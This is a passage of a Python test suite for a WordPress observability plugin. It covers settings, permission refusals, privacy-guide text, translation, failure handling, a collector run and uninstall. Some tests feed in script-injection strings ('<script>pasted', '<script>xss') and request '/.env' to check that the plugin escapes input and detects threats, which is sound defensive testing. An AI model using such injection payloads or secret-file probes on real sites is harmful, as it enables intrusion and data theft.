        self.assertEqual(self.post(self.admin, "centobs_save_fingerprint", _wpnonce=n, fingerprint=f" {self.FINGERPRINT.upper()} \n")[0], 302)
        self.assertEqual(wp("option", "get", "centobs_fingerprint"), self.FINGERPRINT)
        page = self.admin(SETTINGS)[2]
        self.assertNotIn(self.FINGERPRINT, page)
        self.post(self.admin, "centobs_revoke_access", _wpnonce=self.nonce(page, "centobs_revoke_access"))
        self.assertEqual(wp("option", "get", "centobs_fingerprint", check=False), "")

    def test_refusals(self):
        set_token()
        before = wp("option", "get", "centobs_fingerprint")
        n = self.nonce(self.admin(SETTINGS)[2], "centobs_save_fingerprint")
        self.assertEqual(self.post(self.admin, "centobs_save_fingerprint", _wpnonce="0000000000", fingerprint=self.FINGERPRINT)[0], 403)
        self.assertEqual(self.post(self.editor, "centobs_save_fingerprint", _wpnonce=n, fingerprint=self.FINGERPRINT)[0], 403)
        self.assertEqual(self.post(self.editor, "centobs_revoke_access", _wpnonce=n)[0], 403)
        self.assertEqual(self.editor(SETTINGS)[0], 403)
        self.post(visit, "centobs_save_fingerprint", _wpnonce=n, fingerprint=self.FINGERPRINT)
        # A token pasted by mistake instead of its fingerprint is refused, and is not shown again.
        _, h, _ = self.post(self.admin, "centobs_save_fingerprint", _wpnonce=n, fingerprint="centobs_<script>pasted")
        self.assertNotIn("pasted", h["Location"].split("?")[1])
        self.assertEqual(wp("option", "get", "centobs_fingerprint"), before)

    def test_options(self):
        names = {"ip_list": "ip_list_enabled", "detect_threats": "detect_threats", "error_messages": "error_messages",
                 "php_warnings": "php_warnings", "admin_logins": "admin_logins"}
        read = lambda: {field for field, name in names.items() if wp("option", "get", f"centobs_{name}", check=False) == "1"}
        shown = lambda page: {field for field in names if "checked" in re.search(rf'<input[^>]*name="{field}"[^>]*>', page)[0]}
        wp("option", "delete", "centobs_ip_list_enabled", check=False)
        page = self.admin(SETTINGS)[2]
        self.assertEqual(shown(page), {"detect_threats"})
        for text in ("raw.githubusercontent.com", "IP address of your server", "This cannot be guaranteed", "Customer Smith not found",
                     "from an uploaded file", "the name of a form field", "Only if no other plugin", "single administrator"):
            self.assertIn(text, page)
        n = self.nonce(page, "centobs_save_options")
        for ticked in ({"ip_list"}, {"error_messages"}, {"php_warnings"}, {"admin_logins"}, set(names), set()):
            self.assertEqual(self.post(self.admin, "centobs_save_options", _wpnonce=n, **dict.fromkeys(ticked, "1"))[0], 302)
            self.assertEqual((read(), shown(self.admin(SETTINGS)[2])), (ticked, ticked))
            self.assertEqual("centobs_update_ip_list" in scheduled(), "ip_list" in ticked)
        everything = dict.fromkeys(names, "1")
        self.assertEqual(self.post(self.admin, "centobs_save_options", _wpnonce="0000000000", **everything)[0], 403)
        self.assertEqual(self.post(self.editor, "centobs_save_options", _wpnonce=n, **everything)[0], 403)
        self.assertEqual(read(), set())
        self.post(self.admin, "centobs_save_options", _wpnonce=n, detect_threats="1")
        self.assertEqual(read(), {"detect_threats"})
        self.assertEqual(loaded_options(), OFF)

    def test_link_on_the_plugins_screen(self):
        # Right after activation, the administrator is on this screen.
        row = re.search(rf'<tr[^>]*data-plugin="{SLUG}/.*?</tr>', self.admin("/wp-admin/plugins.php")[2], re.S)[0]
        self.assertIn(f'{SETTINGS}">Settings</a>', row)

    def test_unknown_notice_not_shown(self):
        self.assertNotIn("<script>xss", self.admin(SETTINGS + "&centobs_notice=%3Cscript%3Exss")[2])

    def test_privacy_text_suggested(self):
        page = self.admin("/wp-admin/options-privacy.php?tab=policyguide")[2]
        for text in ("Central Observability Connector stores technical measurements", "malicious", "failed logins", "name of your theme",
                     "when one person runs the site", "the name of your browser"):
            self.assertIn(text, page)

    def test_privacy_text_follows_the_options(self):
        guide = lambda: self.admin("/wp-admin/options-privacy.php?tab=policyguide")[2]
        texts = {"centobs_error_messages": ("You record the text of error messages", "but a name may remain"),
                 "centobs_admin_logins": ("You record administrator logins", "without the name"), "centobs_php_warnings": ()}
        for text in sum(texts.values(), ()):
            self.assertNotIn(text, guide())
        for option in texts:
            wp("option", "update", option, "1")
            try:
                page = guide()
                self.assertEqual({text for text in sum(texts.values(), ()) if text in page}, set(texts[option]))
            finally:
                wp("option", "update", option, "0")

    def test_french_translation(self):
        # Written directly: WordPress refuses a language whose own translation is not installed.
        sql("REPLACE INTO wp_options (option_name, option_value, autoload) VALUES ('WPLANG', 'fr_FR', 'yes')")
        try:
            page = self.admin(SETTINGS)[2]
            for text in ("Dernier relevé", "Événements enregistrés", "Empreinte (64 caractères)",
                         "Enregistrer le texte des messages d'erreur", "Compter les avertissements PHP", "Enregistrer les connexions des administrateurs"):
                self.assertTrue(text in html.unescape(page), text)
        finally:
            sql("DELETE FROM wp_options WHERE option_name = 'WPLANG'")


class Failures(unittest.TestCase):
    def test_table_missing(self):
        token = set_token()
        normal = visit("/hello-world/")
        sql(f"RENAME TABLE {TABLE} TO set_aside")
        try:
            code, _, body = visit("/hello-world/")
            self.assertEqual((code, len(body)), (normal[0], len(normal[2])))
            self.assertEqual(pull(token)[0], 503)
            page = Browser().log_in("test-admin")(SETTINGS)
            self.assertEqual(page[0], 200)
            self.assertIn("table is missing or damaged", page[2])
        finally:
            sql(f"RENAME TABLE set_aside TO {TABLE}")
        self.assertEqual(pull(token)[0], 200)


class WithTheCollector(unittest.TestCase):
    def test_from_the_site_to_the_file(self):
        token = set_token()
        php("remember_change( 'plugin_updated', 'shop/shop.php', 'failed' );")
        for option in Privacy.OPTIONS:
            wp("option", "update", option, "1")
        Browser().log_in("test-admin")
        for path in ("/hello-world/", "/", "/?test_exception=1", "/?test_call=closed", "/.env", "/wp-json/neighbour/v1/item/1/a", "/absent/",
                     "/?test_client=1", "/?test_errors=missing", "/?test_mail=1", "/?test_memory=1") * 2:
            visit(path)
        for option in Privacy.OPTIONS:
            wp("option", "update", option, "0")
        visit("/wp-login.php", {"log": "x", "pwd": "x"})
        wp("option", "delete", "centobs_last_state", check=False)
        time.sleep(6)
        with tempfile.TemporaryDirectory() as d:
            d = pathlib.Path(d)
            (d / "token").write_text(token + "\n")
            (d / "token").chmod(0o600)
            command = [sys.executable, str(HERE.parent / "collector/collector.py"), "--url", URL, "--site", "example.com", "--allow-http",
                       "--token", str(d / "token"), "--state", str(d / "state.json"), "--output", str(d / "out.ndjson"), "--limit", "5",
                       "--once", "--format", "flat"]
            try:
                for turn in range(3):
                    if turn == 2:
                        wp("option", "update", "permalink_structure", "")
                        wp("rewrite", "flush")  # From now on, WordPress redirects /wp-json/ elsewhere.
                        wp("option", "update", "test_blank_line", "1")
                        wp("option", "update", "test_early_rest", "1")
                    visit("/")
                    time.sleep(6)
                    r = subprocess.run(command, capture_output=True, text=True)
                    self.assertEqual(r.returncode, 0, r.stderr)
                    self.assertNotIn(token, r.stderr + r.stdout)
                    self.assertNotIn("discarded", r.stderr)
                    self.assertIn("event(s) pulled", r.stderr)
            finally:
                wp("option", "update", "permalink_structure", "/%postname%/")
                wp("rewrite", "flush")
                wp("option", "delete", "test_blank_line", check=False)
                wp("option", "delete", "test_early_rest", check=False)
            lines = [json.loads(line) for line in (d / "out.ndjson").read_text().splitlines()]
        ids = [e["event_id"] for e in lines]
        self.assertGreaterEqual(len(ids), 12)
        self.assertEqual(len(ids), len(set(ids)))
        self.assertEqual({e["event_name"] for e in lines}, {"request", "login_failed", "site_state", "site_change", "admin_login"})
        self.assertIn("connect", [e.get("http_call_error") for e in lines])
        self.assertLessEqual({"Client Dupont unknown, see {email}", "Undefined array key {quoted}", "Could not instantiate mail function."},
                             {e.get(name) for e in lines for name in MESSAGES})
        self.assertIn(("shop", "failed"), [(e.get("component"), e.get("outcome")) for e in lines])


class ZUninstall(unittest.TestCase):
    """Last, in alphabetical order."""

    def test_clean_php_log(self):
        logs = compose("logs", "--no-log-prefix", "web")
        self.assertEqual([line for line in logs.splitlines() if SLUG in line and "PHP " in line], [])

    def test_no_trace_left(self):
        visit("/")
        wp("plugin", "deactivate", SLUG)
        self.assertEqual(count_rows(), 0)
        self.assertNotIn("centobs", scheduled())
        wp("plugin", "uninstall", SLUG)
        self.assertEqual(sql("SHOW TABLES LIKE '%centobs%'"), "")
        self.assertEqual(sql(OUR_OPTIONS), "")
        self.assertEqual(shell(f"ls wp-content/uploads | grep -c {SLUG} || true"), "0")
        self.assertNotIn("centobs", scheduled())
        self.assertEqual(visit("/")[0], 200)
        wp("plugin", "install", f"/dist/{SLUG}.zip", "--activate")
        self.assertEqual(recorded("/")[1]["route"], "front")
        self.assertEqual(loaded_options(), OFF)


if __name__ == "__main__":
    unittest.main()
